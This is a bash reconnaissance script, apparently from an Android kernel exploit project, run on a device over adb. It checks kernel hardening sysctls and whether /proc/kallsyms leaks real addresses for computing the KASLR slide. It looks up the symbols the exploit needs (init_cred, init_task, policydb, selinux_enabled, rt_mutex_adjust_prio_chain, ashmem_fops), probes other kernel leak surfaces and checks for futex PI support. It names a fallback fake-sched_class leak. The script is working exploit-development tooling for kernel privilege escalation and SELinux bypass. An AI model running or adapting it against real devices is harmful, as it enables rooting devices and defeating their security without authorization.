#!/bin/bash
# Run this on the DEVICE before trusting the kallsyms-based slide resolver.
#
#   adb push scripts/probe-device-leaks.sh /data/local/tmp/
#   adb shell sh /data/local/tmp/probe-device-leaks.sh
#
# It reports, from the uid the exploit will actually run as, which kernel
# address surfaces are open.  The offline finding (kptr_restrict=0 -> kallsyms
# works) must be re-confirmed on hardware before the thin layer relies on it.
set -u

echo "=== identity ==="
id 2>/dev/null || echo "id: unavailable"

echo
echo "=== sysctl knobs ==="
for k in kptr_restrict dmesg_restrict perf_event_paranoid unprivileged_bpf_disabled; do
    printf '  %-28s ' "$k"
    cat "/proc/sys/kernel/$k" 2>/dev/null || echo "(unreadable)"
done

echo
echo "=== does kallsyms give real addresses? ==="
head -3 /proc/kallsyms 2>/dev/null | sed 's/^/  /'
if head -1 /proc/kallsyms 2>/dev/null | grep -q '^0000000000000000'; then
    echo "  -> ZEROED: kallsyms is useless here, the exploit must fall back"
    echo "     to the fake-sched_class read-back leak."
else
    echo "  -> REAL addresses: kres_init() will work, slide = _text - base"
fi

echo
echo "=== symbols the exploit needs ==="
for s in _text init_cred init_task init_user_ns policydb selinux_enabled \
         rt_mutex_adjust_prio_chain ashmem_fops; do
    line=$(grep -m1 " $s\$" /proc/kallsyms 2>/dev/null)
    printf '  %-30s %s\n' "$s" "${line:-MISSING}"
done

echo
echo "=== other surfaces ==="
for f in /proc/self/stack /proc/self/syscall /proc/timer_list /proc/slabinfo \
         /proc/vmallocinfo; do
    if [ -r "$f" ]; then echo "  READABLE  $f"; else echo "  denied    $f"; fi
done

echo
echo "=== futex PI present? ==="
grep -E 'hw_futex_pi_enabled' /proc/config.gz 2>/dev/null \
    || zcat /proc/config.gz 2>/dev/null | grep -E 'HW_FUTEX_PI|FUTEX_PI'
